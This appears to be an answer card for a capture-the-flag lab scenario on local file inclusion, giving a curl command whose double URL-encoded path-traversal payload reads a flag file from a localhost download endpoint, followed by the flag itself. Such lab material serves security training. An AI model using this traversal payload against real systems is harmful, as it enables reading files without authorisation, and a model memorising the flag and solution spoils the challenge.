# Scenario 085 — LFI with double URL-encoding bypass

**Port:** 8085 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** LFI-ENC

`curl --path-as-is 'http://localhost:8085/download?file=%252e%252e%252fflag.txt'` (URL decodes to `../`).

## Flag
`FLAG{304c1c6fb58125d6e1a43d37fa4d26bc}`
